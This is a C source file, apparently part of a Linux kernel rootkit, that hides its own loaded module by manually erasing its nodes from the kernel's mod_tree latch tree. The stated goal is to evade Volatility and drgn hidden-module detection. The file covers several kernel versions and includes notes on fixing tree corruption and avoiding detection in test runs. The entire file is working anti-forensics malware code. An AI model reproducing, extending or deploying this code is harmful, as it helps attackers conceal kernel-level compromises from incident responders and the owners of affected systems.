/* mod_tree removal — v6 F3.2 (HIGH RISK, attempt-capped at 3).
 *
 * mod_tree is the kernel's latch_tree_root of module address ranges,
 * used by __module_address()/__module_text_address(). Volatility's
 * linux.hidden_modules walks it to find modules missing from the module
 * list — which is exactly our hidden state. Removing our entry makes
 * the memory-forensics diff come up empty.
 *
 * PREREQUISITE (F3.1, done): all within_module() call sites now use
 * nch_self() (range check against our own recorded text range), so our
 * hooks no longer depend on mod_tree lookups for self-detection.
 *
 * Structure (kernel 6.8):
 *   struct latch_tree_root { seqcount_t seq; struct rb_root tree[2]; };
 *   struct mod_tree_node   { struct latch_tree_node node; struct module *mod; };
 *   struct latch_tree_node { struct rb_node node[2]; };
 * mod->mtn is our entry. latch_tree_remove() is NOT exported, so
 * we erase the rb_node from BOTH rb_trees manually.
 *
 * Risk: __module_address is used by oops unwinding, kallsyms, kprobes.
 * If offsets are wrong → panic. Guarded by:
 *   - resolve mod_tree via kallsyms (not hardcoded address)
 *   - skip erase when the node does not look linked (double-erase guard)
 *   - runs once from the deferred hide work (boot-time, low contention)
 */
#include "../include/core.h"
#include <linux/version.h>

#include "../include/hide_module.h"
#include "../ftrace/hook_helper.h"

/* rb_erase is EXPORTED — safe to call directly */
extern void rb_erase(struct rb_node *, struct rb_root *);

notrace static bool mod_tree_remove_self(void)
{
    static struct latch_tree_root *mod_tree_ptr;
    struct module *mod = THIS_MODULE;

    if (!mod_tree_ptr) {
        mod_tree_ptr = (struct latch_tree_root *)resolve_sym("mod_tree");
        if (!mod_tree_ptr)
            return false;
    }

#ifdef NCH_HAVE_MOD_MEM
    {
        enum mod_mem_type t;
        for (t = 0; t < MOD_MEM_NUM_TYPES; t++) {
            struct rb_node *n0, *n1;
            struct rb_root *r0, *r1;

            if (!mod->mem[t].size)
                continue;

            /* The kernel already erased every init-class node from
             * mod_tree when the module reached MODULE_STATE_LIVE
             * (mod_tree_remove_init). rb_erase() does not clear the
             * erased node's __rb_parent_color or its stale child
             * pointers, so the guard below cannot tell an erased node
             * from a linked one and re-erasing a stale node rewrites
             * OTHER nodes' pointers from stale data — a corrupted
             * latch tree whose mod_find() then misses live modules
             * (measured: C22 mal(self)=<null>, matrix runs
             * 50470270403/50472040772 cell 9, while the identical
             * erase sequence passed one run earlier: whether the
             * stale re-erase corrupts depends on the tree shape). */
            if (mod_mem_type_is_init(t))
                continue;

            n0 = &mod->mem[t].mtn.node.node[0];
            n1 = &mod->mem[t].mtn.node.node[1];
            r0 = &mod_tree_ptr->tree[0];
            r1 = &mod_tree_ptr->tree[1];

            /* One-shot diagnostic (C22 686a55e cell 9): per-type node
             * state before and after the erase. 'gone' after erase
             * means the node was unlinked; 'still-linked' means the
             * guard refused (stale node) and mod_find keeps a path
             * through us. Also print the tree root before, so a
             * corrupted-shape tree is visible. */
            {
                static bool nch_mtdiag_printed;
                if (!READ_ONCE(nch_mtdiag_printed)) {
                    WRITE_ONCE(nch_mtdiag_printed, true);
                    pr_err("nch: mtdiag type %d size %u pre n0pc=%lx n1pc=%lx root0=%px root1=%px\n",
                           t, mod->mem[t].size, n0->__rb_parent_color,
                           n1->__rb_parent_color, r0->rb_node, r1->rb_node);
                }
            }

            /* latch_tree_erase protocol: bump seq, erase [0],
             * bump seq, erase [1]. */
            raw_write_seqcount_latch(&mod_tree_ptr->seq);
            if (n0->__rb_parent_color != 0 || r0->rb_node == n0)
                rb_erase(n0, r0);
            raw_write_seqcount_latch(&mod_tree_ptr->seq);
            if (n1->__rb_parent_color != 0 || r1->rb_node == n1)
                rb_erase(n1, r1);
            {
                static bool nch_mtdiag2_printed;
                if (!READ_ONCE(nch_mtdiag2_printed)) {
                    WRITE_ONCE(nch_mtdiag2_printed, true);
                    pr_err("nch: mtdiag2 type %d post n0pc=%lx n1pc=%lx root0=%px\n",
                           t, n0->__rb_parent_color, n1->__rb_parent_color,
                           r0->rb_node);
                }
            }
        }
    }
#elif defined(NCH_HAVE_CORE_LAYOUT)
    /* >=4.5 and Ubuntu 4.4.x with core_layout backport (e.g. 4.4.210).
     * Both have core_layout.mtn embedded in struct module_layout. */
    {
        int i;
        static struct latch_tree_root *mod_data_tree_ptr;

        for (i = 0; i < 2; i++) {
            struct rb_root *root = &mod_tree_ptr->tree[i];
            struct rb_node *n = &mod->core_layout.mtn.node.node[i];
            if (n->__rb_parent_color == 0 && root->rb_node != n)
                continue;
            rb_erase(n, root);
        }

#ifdef CONFIG_ARCH_WANTS_MODULES_DATA_IN_VMALLOC
        if (!mod_data_tree_ptr)
            mod_data_tree_ptr = (struct latch_tree_root *)resolve_sym("mod_data_tree");
        if (mod_data_tree_ptr) {
            for (i = 0; i < 2; i++) {
                struct rb_root *root = &mod_data_tree_ptr->tree[i];
                struct rb_node *n = &mod->data_layout.mtn.node.node[i];
                if (n->__rb_parent_color == 0 && root->rb_node != n)
                    continue;
                rb_erase(n, root);
            }
        }
#endif
    }
#elif defined(NCH_HAVE_MTN_CORE)
    /* Ubuntu 4.4.302 ABI: mtn_core/mtn_init directly on struct module */
    {
        int i;
        /* mtn_core is still linked while the module is live. mtn_init was
         * already erased by the kernel's own mod_tree_remove_init() when
         * the module reached MODULE_STATE_LIVE, and rb_erase() leaves the
         * erased node's parent color and stale child pointers intact, so
         * re-erasing it rewrites OTHER nodes' pointers from stale data —
         * the same latch-tree corruption fixed in the NCH_HAVE_MOD_MEM
         * path above (C22 mal(self)=<null>). */
        for (i = 0; i < 2; i++) {
            struct rb_root *root = &mod_tree_ptr->tree[i];
            struct rb_node *n = &mod->mtn_core.node.node[i];
            if (n->__rb_parent_color == 0 && root->rb_node != n)
                continue;
            rb_erase(n, root);
        }
    }
#else
    /* 3.10/vanilla <4.5: no mod_tree — list_del in __remove_from_module_list
     * already fully unhides us. */
#endif

    return true;
}

/* called from module_hide_current() after the list_del steps */
notrace void module_hide_mod_tree(void)
{
    /* v8.5 (critic MP-1): the old gate was LINUX_VERSION_CODE < 6.4 —
     * wrong. The latch-tree node exists pre-6.4 as core_layout.mtn
     * under CONFIG_MODULES_TREE_LOOKUP (the #else branch below is the
     * pre-6.4 erase path and was dead code). Gate on the config, not
     * the version: 6.1/5.15/5.10/5.4 cells were trivially flagged by
     * Volatility/drgn hidden_modules diffs. */
#if !defined(CONFIG_MODULES_TREE_LOOKUP) || LINUX_VERSION_CODE < KERNEL_VERSION(4,4,0)
    return;   /* no tree to remove from (3.10: list-only) */
#else
    mod_tree_remove_self();
#endif
}
